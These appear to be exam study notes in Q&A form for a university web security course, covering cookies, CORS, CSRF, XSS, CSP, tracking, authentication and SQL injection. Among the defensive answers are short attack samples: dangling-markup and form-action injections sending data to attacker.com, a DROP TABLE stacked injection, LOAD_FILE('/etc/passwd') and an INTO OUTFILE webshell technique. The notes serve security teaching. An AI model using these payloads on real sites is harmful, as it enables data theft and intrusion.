# Web Security (LTAT.04.018) — Complete Exam Q&A
# University of Tartu | Spring 2026 | Exam: May 26, 2026

---

## LECTURE 1 — HTTP, HTTPS, Cookies

**Q: What does URL stand for and what are its components?**
A: URL stands for Uniform Resource Locator. Its components are: Scheme, Hostname, Port, Path, Query, and Fragment.

**Q: What are the five HTTP response status code categories?**
A: 1xx Informational, 2xx Success, 3xx Redirection, 4xx Client error, 5xx Server error.

**Q: What is the purpose of the HTTP Host header?**
A: It specifies the website hostname the client wants to reach, allowing a single server to host multiple websites.

**Q: What is the HTTP Referer header and what does it contain?**
A: The Referer header (intentionally misspelled) contains the originating URL of the request — the page the user came from.

**Q: What does the HTTP User-Agent header contain?**
A: It contains the browser name and operating system version of the client making the request.

**Q: What is the HTTP Location header used for?**
A: It is a response header that provides the redirection URL when the server responds with a 3xx redirect.

**Q: Why should sensitive data be sent in a POST request body rather than a GET request?**
A: GET request parameters appear in the URL (which gets logged, cached, and stored in browser history), whereas POST body data is not exposed in the URL.

**Q: What is the DOM?**
A: The Document Object Model (DOM) is a tree-structured representation of an HTML document that JavaScript can navigate and modify.

**Q: What are the three browser engines and which browsers use them?**
A: Blink (used by Chromium-based browsers: Chrome, Edge, Opera, Brave), Gecko (Firefox), and WebKit (Safari). All iOS browsers are forced to use WebKit.

**Q: What is site isolation in browsers?**
A: Site isolation puts pages from different sites into separate processes, preventing a compromised page from accessing data from another site's process. Chromium and Firefox implement this.

**Q: What are the three categories of web security attacks?**
A: (1) Server-side attacks targeting server code, (2) Client-side attacks targeting the user's session, (3) Web technology/browser attacks targeting the user via browser APIs.

**Q: What is an HTTP session cookie?**
A: A cookie set without an Expires or Max-Age attribute; it is deleted when the browser is closed.

**Q: How does a server set a cookie?**
A: Via the Set-Cookie HTTP response header, e.g.: `Set-Cookie: session-id=12345; Secure; HttpOnly; SameSite=Lax`

**Q: How does a browser send cookies back to the server?**
A: Via the Cookie HTTP request header, e.g.: `Cookie: session-id=12345`

**Q: What must a Session ID be?**
A: Unique and unpredictable (random).

**Q: What does the cookie Expires attribute do?**
A: It sets a specific date/time at which the cookie expires and is deleted by the browser.

**Q: What does the cookie Max-Age attribute do?**
A: It sets the number of seconds until the cookie expires. Setting Max-Age=0 deletes the cookie.

**Q: What does the HttpOnly cookie attribute do?**
A: It prevents JavaScript from accessing the cookie via document.cookie, protecting against XSS-based cookie theft.

**Q: What does the Secure cookie attribute do?**
A: It ensures the cookie is only sent over HTTPS connections, not plain HTTP.

**Q: What does the SameSite cookie attribute do?**
A: It controls whether a cookie is sent with cross-site requests; it is an anti-CSRF hardening feature.

**Q: What does the cookie Domain attribute do?**
A: It defines which host(s) the cookie is sent to. If set, the cookie is sent to that domain and all its subdomains.

**Q: What is the risk of setting the Domain cookie attribute?**
A: If Domain=example.com is set, the cookie is sent to all subdomains (e.g., mail.example.com), which could steal it.

**Q: What is cookie tossing?**
A: When the Domain attribute is absent, the root domain and all subdomains can inject cookies into the target domain's cookie jar.

**Q: What does the __Host- cookie prefix enforce?**
A: It requires the cookie to have the Secure attribute, be set from HTTPS, have Path=/, and have NO Domain attribute.

**Q: What does the __Secure- cookie prefix enforce?**
A: It requires the cookie to be set over HTTPS and have the Secure attribute.

**Q: What is HSTS?**
A: HTTP Strict Transport Security — a response header that instructs the browser to always use HTTPS for that domain, preventing plaintext HTTP connections.

**Q: What is the HSTS header syntax?**
A: `Strict-Transport-Security: max-age=<seconds>; includeSubDomains; preload`

**Q: Why is simply redirecting HTTP to HTTPS not enough?**
A: Because the initial HTTP request is already sent in plaintext (cookies without Secure can be stolen), and a network attacker can strip the redirect (TLS/SSL stripping attack).

**Q: What is the HSTS preload attribute and why is it needed?**
A: It submits the domain to browsers' built-in HSTS preload lists (hstspreload.org), so HTTPS is enforced even on the very first visit, before any HSTS header is received.

**Q: What is a TLS/SSL stripping attack?**
A: A network attacker intercepts an HTTP request and removes the redirect to HTTPS, keeping the victim on a plaintext HTTP connection.

**Q: What is the Same-Site Policy?**
A: A policy based on the registrable domain (eTLD+1) used for scoping cookies, site isolation, and resource limits. Less strict than Same-Origin Policy.

**Q: What is eTLD+1?**
A: The effective Top-Level Domain plus one label (e.g., example.com or example.co.uk), determined using the Public Suffix List.

**Q: What is the Public Suffix List?**
A: A Mozilla-maintained list of domain suffixes used by browsers to determine the registrable domain for cookie scoping and same-site policy.

**Q: In PHP, what must come before session_start()?**
A: All session configuration calls like session_set_cookie_params() and ini_set() for session settings must be called before session_start().

---

## LECTURE 2 — Same-Origin Policy (SOP), CORS, XS-Leaks

**Q: What is the "core security guarantee" of the web?**
A: Users can safely visit arbitrary websites and execute scripts provided by those websites — the website must not be able to compromise the browser or see/interfere with the user's interaction with other websites.

**Q: What is the Same-Origin Policy (SOP)?**
A: A browser security policy that prevents scripts running in one origin from accessing resources of another origin.

**Q: What defines an origin?**
A: An origin is defined by the tuple: (scheme, host, port). All three must match for two URLs to be same-origin.

**Q: Is SOP stricter than Same-Site Policy?**
A: Yes. SOP requires scheme + host + port to match; Same-Site Policy only requires the registrable domain to match.

**Q: What does SOP allow vs. forbid regarding cross-origin content?**
A: Cross-origin embedding (e.g., `<img>`, `<iframe>`) is allowed, but cross-origin reads (accessing the content via JavaScript) are forbidden.

**Q: Can a same-origin parent frame access a child iframe's DOM?**
A: Yes, same-origin frames have full access to each other's DOM.

**Q: Can a cross-origin parent frame access a child iframe's DOM?**
A: No. Attempting to access window.frames[0].document throws a DOMException security error.

**Q: Even without DOM access, what can cross-origin frames/windows still do to each other?**
A: They can still navigate each other using location.replace() (and the child can redirect the parent). This is called tabnabbing.

**Q: What is the postMessage API?**
A: A browser API that allows cross-origin communication between frames and windows. The sender calls window.postMessage() and the receiver listens for the "message" event.

**Q: What security checks are important when using postMessage?**
A: The sender should specify the target origin (not "*"), and the receiver should validate event.origin before processing the message.

**Q: What is CORS?**
A: Cross-Origin Resource Sharing — a mechanism that allows a server to grant cross-origin scripts access to its responses via specific HTTP headers.

**Q: What CORS headers must a server return to allow credentialed cross-origin access?**
A: `Access-Control-Allow-Origin: https://source-origin.com`, `Access-Control-Allow-Credentials: true`, and `Vary: Origin`.

**Q: What CORS header is sufficient for credential-less cross-origin requests?**
A: `Access-Control-Allow-Origin: *`

**Q: What is a CORS preflight request?**
A: An OPTIONS request sent automatically by the browser before a non-simple cross-origin request to ask the server if the actual request is permitted.

**Q: What makes a fetch request a "simple request"?**
A: Method is GET, POST, or HEAD; headers are from a limited set (Accept, Accept-Language, Content-Language, Content-Type with limited values).

**Q: What is an XS-Leak?**
A: A cross-site leak — a browser side-channel attack that allows an attacker to infer information about a victim's state on another website (e.g., whether they are logged in).

**Q: Give an example of an XS-leak using timing.**
A: An attacker times a fetch() request to a target site; if the response takes longer for logged-in users (due to more data to generate), the attacker can infer the user's login status.

**Q: How can an <img> element be used for an XS-leak?**
A: The attacker can check image dimensions (which leak if a variable-size image is returned) or listen for onload/onerror events to detect HTTP 200 vs 404 status codes.

**Q: How can an <iframe> be used to detect focusable elements on another site?**
A: By loading the cross-origin page with a fragment (#elementId) and listening for the parent's blur event — if focus moves to the iframe's element, the element exists.

**Q: What is COOP and what does it prevent?**
A: Cross-Origin-Opener-Policy — when set to `same-origin`, it prevents other websites from getting a window handle reference to the site, preventing frame-counting XS-leaks and window navigation attacks.

**Q: What does the COOP header look like?**
A: `Cross-Origin-Opener-Policy: same-origin`

**Q: How do you prevent your website from being framed by other sites?**
A: Use `Content-Security-Policy: frame-ancestors 'none';` or the obsolete `X-Frame-Options: DENY`.

**Q: What is the sandbox attribute on an iframe?**
A: It applies restrictions to the framed content (blocking scripts, same-origin access, popups, navigation) unless explicitly re-enabled with allow-* parameters.

**Q: What is Mixed Content?**
A: When an HTTPS page loads resources over HTTP. Active mixed content (scripts, stylesheets, iframes, fetch) is blocked; passive mixed content (images, video, audio) is upgraded to HTTPS.

**Q: What is a Null (opaque) origin?**
A: An origin of "null" assigned to content from file://, data:// URLs, and sandboxed iframes without allow-same-origin.

**Q: What is a DNS Rebinding attack?**
A: An attack where an attacker controls a domain's DNS TTL and changes the IP after the browser loads malicious JS, making the browser think it's accessing the same origin while actually contacting a different server (e.g., a local network device).

**Q: What are the preconditions for a DNS Rebinding attack?**
A: No validation of the Host header on the target server, and no HTTPS (or attacker controls the certificate).

**Q: What is document.domain and why is it deprecated?**
A: Setting document.domain to a shared parent domain relaxes SOP between same-site subdomains. It is deprecated because it weakens security.

---

## LECTURE 3 — CSRF

**Q: What is CSRF?**
A: Cross-Site Request Forgery — an attack that forces a user's browser to send an unintended HTTP request to a website where they are authenticated, using their session cookies.

**Q: Why is CSRF possible?**
A: Because the attacker can predict the request parameters, and session cookies are automatically included in cross-site requests.

**Q: Is a CSRF attack blind?**
A: Yes — the attacker cannot see the server's response.

**Q: Does converting a GET action to POST prevent CSRF?**
A: No. An attacker can auto-submit a hidden POST form from their website.

**Q: What is the most reliable CSRF defense mechanism?**
A: CSRF tokens — unique, secret, unpredictable values bound to the user's session, included in each state-changing request and validated server-side.

**Q: Should CSRF tokens be stored in cookies?**
A: No. Storing them in cookies defeats the purpose since cookies are automatically sent cross-site.

**Q: What is Referer-based CSRF validation?**
A: Checking that the HTTP Referer header contains the website's own domain. It is simple but fragile — Referer can be omitted or suppressed.

**Q: How can an attacker suppress the Referer header?**
A: Using rel="noreferrer" on a link, or a `<meta name="referrer" content="no-referrer">` tag, or a Referrer-Policy: no-referrer header.

**Q: If Referer is missing, should the request be accepted or rejected?**
A: Rejected — requests without a Referer header must be rejected for Referer-based CSRF protection to work.

**Q: What are Fetch Metadata request headers?**
A: Headers (Sec-Fetch-Dest, Sec-Fetch-Mode, Sec-Fetch-Site, Sec-Fetch-User) that inform the server about the context of the request, allowing it to block unauthorized cross-origin requests.

**Q: What does Sec-Fetch-Site: cross-site mean?**
A: The request originated from a different site than the target.

**Q: What does SameSite=Lax protect against?**
A: POST-based CSRF and some GET-based CSRF (cookies are omitted in cross-site subresource requests like <img>, <iframe>, fetch()), but cookies are included in top-level navigation like <a href> clicks.

**Q: What does SameSite=Strict protect against?**
A: Both GET and POST CSRF — cookies are not sent in any cross-site requests, including top-level navigation.

**Q: What does SameSite=None mean?**
A: The cookie is sent on all cross-site requests — no CSRF protection.

**Q: What is the default SameSite value in Chromium?**
A: Lax.

**Q: Does SameSite=Lax prevent CSRF from subdomains?**
A: No — CSRF attacks from https://*.example.com are still possible.

**Q: What is a non-simple fetch request and how does it help against CSRF?**
A: A request that requires a CORS preflight (e.g., using a custom header like X-YOURSITE-CSRF-PROTECTION or Content-Type: application/json). If the server checks for this header, it acts as a CSRF token for API endpoints.

**Q: What is the Partitioned cookie attribute?**
A: A Chromium-only attribute (CHIPS) that partitions cookie storage per top-level site, so a cookie set on A.com while embedded in B.com is separate from the same cookie on C.com.

**Q: What is HTTP method mixing and why is it dangerous?**
A: When a server reads parameters from both GET and POST (e.g., $_REQUEST in PHP), an attacker can convert a POST-only action to a GET-based CSRF attack.

**Q: What is HTTP method override?**
A: A technique where a hidden field (_method) or header (X-HTTP-Method-Override) is used to override the actual HTTP method. It can be abused to bypass method-based CSRF protection.

---

## LECTURE 4 — XSS

**Q: What is XSS?**
A: Cross-Site Scripting — a vulnerability where an attacker injects malicious HTML/JavaScript into a web page that is then executed in the victim's browser.

**Q: What are the two main types of XSS?**
A: Reflected XSS (payload comes from the request and is immediately reflected back) and Stored XSS (payload is saved in the database and served to other users).

**Q: What is the difference between reflected and stored XSS in terms of impact?**
A: Stored XSS is more powerful — it doesn't require social engineering, is not affected by cross-origin request restrictions, and can target multiple victims.

**Q: What is Self-XSS?**
A: An XSS where the stored payload is only returned to the attacker themselves. It may become exploitable if combined with other vulnerabilities like login CSRF.

**Q: How can XSS steal session cookies?**
A: By accessing document.cookie via JavaScript and sending it to an attacker-controlled server (e.g., via an Image request with the cookie in the URL).

**Q: What cookie attribute prevents XSS-based cookie theft?**
A: HttpOnly — it prevents JavaScript from reading the cookie via document.cookie.

**Q: Can JavaScript delete or overwrite an HttpOnly cookie?**
A: Yes — via the Cookie Jar Overflow Attack (flooding the cookie jar to force deletion of HttpOnly cookies).

**Q: Can XSS bypass CSRF protections?**
A: Yes — XSS running in the victim's origin can read CSRF tokens from the page and perform authenticated requests.

**Q: What is DOM-based XSS?**
A: XSS where the payload never reaches the server — it is written into the DOM by client-side JavaScript using unsafe sinks like innerHTML or document.write().

**Q: Name some dangerous JavaScript sinks.**
A: document.write(), innerHTML, eval(), setTimeout() with string argument, location.href with untrusted data.

**Q: What are the five characters that must be HTML-encoded to prevent XSS in HTML context?**
A: & → &amp;, < → &lt;, > → &gt;, " → &quot;, ' → &#x27;

**Q: What PHP function performs HTML encoding?**
A: htmlspecialchars($input, ENT_QUOTES)

**Q: How should untrusted data be encoded when inserted into a URL query parameter?**
A: Using percent-encoding (rawurlencode() in PHP) — all non-alphanumeric characters except -_.~ are replaced with %XX.

**Q: What must you never insert untrusted data into directly (forbidden XSS contexts)?**
A: Inside `<script>` tags, HTML comments, HTML tag names, attribute names, and `<style>` blocks — no encoding will make these safe.

**Q: What is DOMPurify?**
A: A JavaScript library that sanitizes HTML to remove dangerous elements and attributes, used to safely render user-provided HTML.

**Q: What is a Cookie Bomb attack?**
A: Setting a very large cookie (e.g., 10,000 character value) that causes the server to reject all subsequent requests from that client (DoS via oversized Cookie header).

**Q: Where can XSS payloads be stored besides form fields?**
A: In HTTP headers like Referer and User-Agent that are logged and later displayed in admin panels.

**Q: How is JavaScript executed from a data: URL?**
A: `<iframe src="data:text/html,<script>alert(1)</script>">` — runs in null (opaque) origin.

**Q: What is Subresource Integrity (SRI)?**
A: A browser security feature where a script tag includes an integrity attribute with a cryptographic hash, ensuring the external script hasn't been tampered with.

---

## LECTURE 5 — CSP

**Q: What is Content Security Policy (CSP)?**
A: An HTTP response header that tells the browser which sources of content (scripts, styles, images, etc.) are allowed to load, reducing XSS impact.

**Q: What does script-src 'self' in CSP do?**
A: It allows JavaScript to be loaded only from the same origin, and blocks all inline scripts and event handlers.

**Q: Why does CSP with script-src 'self' require moving all JS to files?**
A: Because inline scripts (onclick attributes, <script> blocks, javascript: URLs) are blocked unless explicitly allowed.

**Q: What is a CSP nonce?**
A: A unique, random value included in the CSP header and in the nonce attribute of allowed <script> tags. Only scripts with the matching nonce value are executed.

**Q: Why must a CSP nonce be unique per HTTP response?**
A: If reused, an attacker who can inject HTML could reuse the known nonce to execute their malicious script.

**Q: What is CSP base-uri and why should it be set to 'none'?**
A: It restricts the `<base>` tag. If not restricted, an attacker can inject `<base href="https://attacker.com/">` to redirect relative script URLs to the attacker's server, bypassing nonce-based CSP.

**Q: What does the default-src CSP directive do?**
A: It acts as a fallback for all resource types that don't have their own specific directive (e.g., if img-src is absent, default-src applies).

**Q: What CSP directive controls where fetch/XHR requests can go?**
A: connect-src

**Q: What CSP directive controls form submissions?**
A: form-action

**Q: Can CSP prevent data exfiltration via top-level navigation?**
A: No — window.location redirects are not blocked by CSP's connect-src or img-src directives.

**Q: What is CSS Injection?**
A: An attack where an attacker injects CSS into a page and uses it to exfiltrate data (e.g., reading hidden input values by triggering background image loads based on attribute selectors).

**Q: What is DOM Clobbering?**
A: An attack where HTML elements with specific id/name attributes overwrite JavaScript global variables or properties (e.g., document.cookie), interfering with script execution.

**Q: What is a dangling markup injection attack?**
A: An HTML injection technique where an attacker injects an unclosed tag (e.g., `<img src='https://attacker.com/?q=`) that causes subsequent page content (like CSRF tokens) to be sent to the attacker as part of the URL.

**Q: What is an open redirect?**
A: A vulnerability where a website redirects users to an attacker-controlled URL specified in a request parameter, used for phishing.

**Q: What is the Permissions-Policy header?**
A: An HTTP header (Chromium-only) that controls which browser features (camera, microphone, geolocation, etc.) are available to the page and its iframes.

**Q: What does form action injection do?**
A: An attacker injects a `<form action="https://attacker.com/">` tag that hijacks a legitimate form submission, sending credentials to the attacker.

---

## LECTURE 6 — UI Attacks

**Q: What is clickjacking?**
A: An attack where an attacker overlays a transparent iframe of a legitimate website on top of a decoy page, tricking users into clicking on the legitimate site's UI elements unknowingly.

**Q: How do you prevent clickjacking?**
A: Using `Content-Security-Policy: frame-ancestors 'none';` to prevent framing, or SameSite session cookies.

**Q: What is a homograph attack?**
A: An attack using lookalike Unicode characters in domain names (e.g., using Cyrillic "а" instead of Latin "a") encoded as Punycode (xn--) to deceive users.

**Q: What is the Right-to-Left Override (RLO) trick?**
A: Using the Unicode character U+202E to reverse text display direction, making a malicious file like "harmless[RLO]fdp.exe" appear as "harmless.exe.pdf".

**Q: What is the inception bar attack?**
A: A phishing technique on mobile browsers where a malicious site replaces the real address bar with a fake one showing a legitimate URL.

**Q: What is a user activation (gesture) requirement?**
A: Certain browser APIs (popups, fullscreen, clipboard) require a recent user interaction (mousedown, click, keydown, etc.) before they can be invoked.

**Q: How long is a user activation valid in Chromium?**
A: Approximately 5 seconds.

**Q: What is cursorjacking?**
A: An attack that draws a fake cursor offset from the real cursor position, tricking users into clicking on different elements than they intend.

**Q: How can an attacker hide the mouse cursor?**
A: Using CSS: `html { cursor: none; }`

**Q: What is pointer lock?**
A: A browser API (canvas.requestPointerLock()) that hides the cursor and gives the page raw mouse movement data, used legitimately in games but abusable for UI attacks.

**Q: What is a DevTools detection technique using timing?**
A: The page runs `start = new Date(); debugger; end = new Date();` — if the time difference exceeds ~100ms, the DevTools debugger is open.

**Q: What browser API is used to access the camera and microphone?**
A: navigator.mediaDevices.getUserMedia({video: true, audio: true})

**Q: What is the speechSynthesis API?**
A: A browser API that synthesizes speech: `window.speechSynthesis.speak(new SpeechSynthesisUtterance('text'))` — requires user activation in Chrome.

**Q: What is tabnabbing?**
A: An attack where a cross-origin opened window uses window.opener.location.replace() to navigate the parent tab to a phishing page while the user is not watching.

**Q: How can the opener relationship be broken to prevent tabnabbing?**
A: Using rel="noopener" on links, or the COOP header (Cross-Origin-Opener-Policy: same-origin).

---

## LECTURE 7 — Tracking & Fingerprinting

**Q: What is web tracking?**
A: Linking HTTP requests (across the same or different websites) to the same user, used for visitor counting, behavioral profiling, ad targeting, and fraud detection.

**Q: What is link decoration tracking?**
A: Embedding a unique user identifier in a URL parameter (e.g., `<a href="/page?id=abc123">`).

**Q: What is bounce/redirect tracking?**
A: A tracking technique where clicking a link first redirects through a tracker's domain (which sets a cookie with a visitor ID) before forwarding to the destination.

**Q: What is CNAME cloaking?**
A: A tracking technique where a first-party subdomain (e.g., track.example.com) is a CNAME alias for a third-party tracker (x.tracker.com), bypassing tracker blocklists.

**Q: What security risk does CNAME cloaking introduce?**
A: Domain-scoped cookies (those without a specific Domain attribute) are sent to the CNAME subdomain, leaking them to the tracker.

**Q: What is state partitioning?**
A: A browser privacy feature that partitions cookies, DOM storage, and networking state (HTTP cache, HSTS) per top-level site, preventing cross-site tracking.

**Q: What is third-party cookie blocking?**
A: Removing or partitioning cookies with SameSite=None in cross-site subresource requests. Firefox, Safari, and Brave block these; Chromium/Chrome does not.

**Q: What is passive fingerprinting?**
A: Identifying a user based on data the browser sends automatically without JavaScript — IP address, HTTP headers, network packet characteristics. Impossible to detect.

**Q: What is active fingerprinting?**
A: Querying browser/device characteristics via JavaScript APIs (screen size, fonts, GPU, etc.) to create a unique identifier.

**Q: What JavaScript property reveals the number of CPU cores?**
A: navigator.hardwareConcurrency

**Q: What JavaScript property reveals device memory?**
A: navigator.deviceMemory (possible values: 0.25, 0.5, 1, 2, 4, 8 GB)

**Q: What is canvas fingerprinting?**
A: Rendering text/graphics on an HTML5 canvas and reading the pixel data — rendering differences between GPUs/fonts produce a unique hash per device.

**Q: What WebGL properties reveal GPU information?**
A: UNMASKED_VENDOR_WEBGL (e.g., "Google Inc. (Intel)") and UNMASKED_RENDERER_WEBGL (e.g., "ANGLE (Intel, Mesa...)").

**Q: What does the Tor Browser do to prevent fingerprinting?**
A: Uses a different IP per site, enforces English locale and UTC timezone, rounds inner content to 200x100px, blocks third-party cookies, fixes font set, disables or randomizes Canvas/WebGL/Audio APIs, and clamps clock resolution to 100ms.

**Q: What is a cookie banner and when is consent required?**
A: A UI element requesting user consent for tracking. Consent is required for analytics, marketing, and tracking cookies, but NOT for strictly necessary cookies (authentication, preferences).

**Q: What is the JA3 fingerprint?**
A: An MD5 hash of TLS Client Hello parameters (version, ciphers, extensions, elliptic curves, EC point formats) that uniquely identifies a TLS client implementation.

---

## LECTURE 8 — Browser Extensions

**Q: What is a browser extension service worker (background script)?**
A: A background script that runs without access to page DOM, handles events, and has access to WebExtensions APIs like chrome.storage and chrome.webNavigation.

**Q: What is a content script?**
A: A script injected into web pages by a browser extension. It can access and modify the page DOM (XSS capability) but has limited access to WebExtensions APIs.

**Q: Can a website's CSP block an extension's content script?**
A: Yes — content scripts are restricted by the website's CSP, but extensions can bypass this by modifying HTTP response headers.

**Q: How do content scripts communicate with the service worker?**
A: Using chrome.runtime.sendMessage() from the content script and chrome.runtime.onMessage.addListener() in the service worker.

**Q: What is remotely hosted code in extensions and why is it a risk?**
A: Code that an extension fetches from a remote server at runtime. Manifest v3 prohibits this, but attackers evade this via dynamic method invocation or embedded JS interpreters.

**Q: Does removing a malicious extension from the Chrome Web Store remove it from users' browsers?**
A: No — removal from CWS does not uninstall already-installed extensions.

**Q: What are the most common malicious extension attack types?**
A: Browsing history collection, affiliate fraud, ad injection, search hijacking, and password stealing.

**Q: What high-risk permission allows an extension to read and change all data on all websites?**
A: The `debugger`, `pageCapture`, `proxy`, or `tabCapture` permissions (or host permissions for all URLs).

**Q: What extension permission allows reading clipboard data?**
A: clipboardRead

**Q: What is the "Enable on click" mitigation for extensions?**
A: Configuring an extension to only activate on sites the user explicitly clicks to enable it on, limiting its access to a specific site.

---

## LECTURE 9 — Bots & CAPTCHAs

**Q: What is a web bot?**
A: An automated program that browses the web to perform tasks like indexing (crawlers), data collection (scrapers), task automation, vulnerability scanning, or DDoS/brute-force attacks.

**Q: What is robots.txt?**
A: A file at the website root that instructs web crawlers which paths they may or may not access. It is advisory only — malicious bots ignore it.

**Q: Can robots.txt leak sensitive information?**
A: Yes — it can reveal hidden paths, admin panels, or backup directories.

**Q: What is Googlebot IP validation?**
A: Verifying that a request claiming to be from Googlebot actually comes from Google's IP ranges via reverse DNS lookup.

**Q: What Python library is commonly used for HTTP requests in bots?**
A: requests (import requests)

**Q: What Python library is used for HTML parsing in scrapers?**
A: BeautifulSoup (from bs4 import BeautifulSoup)

**Q: What is Selenium used for?**
A: Browser automation — controlling a real browser programmatically to interact with websites as a human would.

**Q: What is the X-Forwarded-For header and how can it be abused?**
A: A header added by proxies to identify the original client IP. It can be spoofed by attackers to bypass IP-based rate limiting.

**Q: What is a JA3 fingerprint used for in bot detection?**
A: To identify the TLS client library being used (e.g., Python requests vs. a real browser), catching bots that don't use browser-like TLS.

**Q: What is HTTP/2 fingerprinting?**
A: Identifying clients based on the specific HTTP/2 settings and HPACK headers they send, which differ between browser implementations and HTTP libraries.

**Q: What is a CAPTCHA relay attack?**
A: An attack where a bot presents the CAPTCHA to a real human on a different site (e.g., a free service) who solves it, and the solution is relayed back to the bot.

**Q: What is a honeypot in bot detection?**
A: A hidden form field or link that is invisible to human users but gets filled in or accessed by bots, triggering bot detection.

**Q: What mouse movement data can be used to detect bots?**
A: The coordinates (clientX, clientY) and timing of mousemove events — humans produce curved, smooth movements while bots produce straight or absent movements.

**Q: What is a SOCKS5 proxy and how is it created via SSH?**
A: A proxy that tunnels TCP connections. An SSH SOCKS proxy is created with: `ssh -D 8888 user@example.com`

---

## LECTURE 10 — Authentication & Session Management

**Q: What are the weaknesses of username/password authentication?**
A: Password guessing, password reuse, phishing, shoulder surfing, keylogging.

**Q: What is HTTP Basic Authentication?**
A: A simple authentication scheme where credentials are encoded in Base64 and sent in the Authorization header. It has no built-in logout and no control over the login UI.

**Q: What is password spraying?**
A: A brute-force technique that tries one common password against many usernames, avoiding account lockouts triggered by many attempts on one account.

**Q: Should password composition rules (e.g., must include uppercase + digit) be enforced?**
A: No — best practice is NOT to enforce character composition requirements, but to enforce minimum length and block common/compromised passwords.

**Q: Should paste functionality be blocked on password fields?**
A: No — blocking paste (`onpaste="return false"`) is bad practice. Pasting enables use of long passwords and mitigates keylogging.

**Q: Should autocomplete be disabled on password fields?**
A: No — `autocomplete="off"` is bad practice. Autofill helps users and helps detect phishing sites.

**Q: Should passwords be changed on a regular schedule?**
A: No — regular forced password changes are not recommended.

**Q: What is a salt in password hashing?**
A: A unique random value appended to each password before hashing. It prevents rainbow table attacks and multi-user cracking.

**Q: What is a pepper in password hashing?**
A: An application-wide secret value appended to passwords before hashing, stored separately from the database. It prevents cracking even if the database hash is leaked.

**Q: What is bcrypt and why is it used for passwords?**
A: A slow hashing function designed for passwords — its cost parameter makes brute-force attacks computationally expensive.

**Q: What are the requirements for a secure password reset link?**
A: It must be one-time use, expire after ~1 hour, invalidate previous reset links, and contain an unpredictable random token.

**Q: What is account enumeration?**
A: A vulnerability where an attacker can determine whether a username/email exists based on different error messages, response timing, or behavior differences (GDPR violation).

**Q: What is a session fixation attack?**
A: An attack where the attacker forces the victim to use a known session ID, then after the victim logs in, the attacker uses that same ID to access the victim's account.

**Q: How do you prevent session fixation?**
A: Call session_regenerate_id(TRUE) after successful authentication to replace the old session ID with a new one.

**Q: What must happen to other sessions when a user changes their password?**
A: All other active sessions must be invalidated, and the session ID regenerated.

**Q: How does the localStorage storage event enable cross-tab logout?**
A: One tab sets `localStorage.setItem('isLoggedOut', 'true')` on logout; other tabs listen for the storage event and redirect to login when they detect this key.

**Q: What is the sendBeacon API used for in session management?**
A: To send a logout request reliably when a tab/window is about to unload, using the beforeunload event.

**Q: What is the PSD2 inactivity timeout requirement for online banking?**
A: The session must expire after no more than 5 minutes of inactivity.

**Q: What does the Clear-Site-Data header do?**
A: It instructs the browser to clear cached data, cookies, and storage for the site on logout: `Clear-Site-Data: "cache", "cookies", "storage"`

**Q: How is a cookie properly deleted server-side?**
A: By setting it with Max-Age=0 and the same Domain, Path, Secure, and HttpOnly attributes as when it was set.

---

## LECTURE 11 — Authorization

**Q: What is the difference between authentication and authorization?**
A: Authentication verifies who the user is; authorization determines what they are allowed to do.

**Q: What is RBAC?**
A: Role-Based Access Control — access decisions based on the user's role (e.g., admin, manager, user).

**Q: What is ABAC?**
A: Attribute-Based Access Control — access decisions based on multiple attributes of the user, resource, and environment (e.g., role, department, time of day).

**Q: What is ReBAC?**
A: Relationship-Based Access Control — access decisions based on relationships between entities (e.g., does this user have manager access to this specific project?).

**Q: What is an IDOR vulnerability?**
A: Insecure Direct Object Reference — when a user can modify an identifier (e.g., ?id=123 → ?id=124) in a request to access another user's data without authorization.

**Q: What is forced browsing?**
A: Directly accessing URLs (e.g., /admin/dashboard, /uploads/private.pdf) that are not linked in the UI but lack proper authorization checks.

**Q: What is Execution After Redirect (EAR)?**
A: A vulnerability where code continues to execute after a redirect (e.g., header('Location: /login.php')) because die() or exit() is missing, allowing unauthorized access.

**Q: What is a client-side authorization flaw?**
A: When authorization is only enforced in the client (e.g., hiding a button with JS, readonly HTML fields, client-side cookies) but not validated server-side.

**Q: Why is trusting a client-side cookie like Admin=false dangerous?**
A: The user can modify cookie values in the browser, changing false to true to gain unauthorized access.

**Q: What is the principle of least privilege in database access?**
A: Granting each database user only the minimum permissions needed for their function (e.g., SELECT only for read-only users, never connecting as root).

**Q: Is UUID v1 safe to use as an IDOR-resistant identifier?**
A: No — UUID v1 is time and machine-ID based and is predictable. UUID v4 (122 random bits) is safe.

**Q: What is a MongoDB ObjectId and what can it reveal?**
A: A 12-byte identifier containing a timestamp, random value, and counter. The timestamp can be decoded to reveal when the document was created and can be used for IDOR.

**Q: What is a capability URL?**
A: A URL that grants access to a resource directly (e.g., a password reset link or shared document link). It must be treated like a password — protected from leakage, expirable, and revocable.

**Q: Where should authorization checks be enforced?**
A: At every trust boundary, including the web server (first line of defense), and centrally in the application logic — never only on the client side.

---

## LECTURE 12 — SQL Injection

**Q: What is SQL injection?**
A: A vulnerability where untrusted user input is embedded directly into a SQL query, allowing an attacker to manipulate the query logic.

**Q: What is the impact of SQL injection?**
A: Unauthorized reading of any database table, deletion or modification of data, and subversion of application logic (e.g., authentication bypass).

**Q: What is a UNION-based SQL injection?**
A: An attack that appends a UNION SELECT statement to read data from other tables. The number of columns and data types must match the original query.

**Q: What information_schema table lists all databases?**
A: information_schema.schemata (column: schema_name)

**Q: What information_schema table lists all tables?**
A: information_schema.tables (columns: table_schema, table_name)

**Q: What is blind SQL injection?**
A: SQL injection where the result is not directly returned — the attacker infers information through timing (SLEEP()) or conditional behavior.

**Q: What MySQL function causes a time delay for blind SQLi?**
A: SLEEP(n) — pauses execution for n seconds.

**Q: What is a batched (stacked) query injection?**
A: Injecting a semicolon followed by an additional SQL statement (e.g., `'; DROP TABLE users;--`). Support depends on the database driver.

**Q: Why is addslashes() not safe for SQL injection prevention?**
A: It is ineffective with certain multi-byte character encodings and does not protect all contexts.

**Q: What is the correct way to prevent SQL injection in PHP?**
A: Use parameterized prepared statements with bind_param() — they separate SQL code from data.

**Q: Must LIKE wildcards (% and _) be handled separately in prepared statements?**
A: Yes — prepared statements don't escape wildcards, so % and _ must be manually escaped/removed if used in LIKE queries.

**Q: What MySQL privilege allows reading files from the filesystem?**
A: The FILE privilege, used with LOAD_FILE('/etc/passwd').

**Q: What MySQL statement writes query results to a file?**
A: `SELECT ... INTO OUTFILE '/path/to/file'` — can be used to write a PHP webshell.

**Q: What MySQL system variable restricts file read/write locations?**
A: secure_file_priv — limits where LOAD_FILE and INTO OUTFILE can read/write.

**Q: What hashcat mode cracks MySQL password hashes?**
A: Mode -m 300 (MySQL4.1+ double SHA1 / mysql_native_password).

**Q: Can you use prepared statements to sanitize table or column names?**
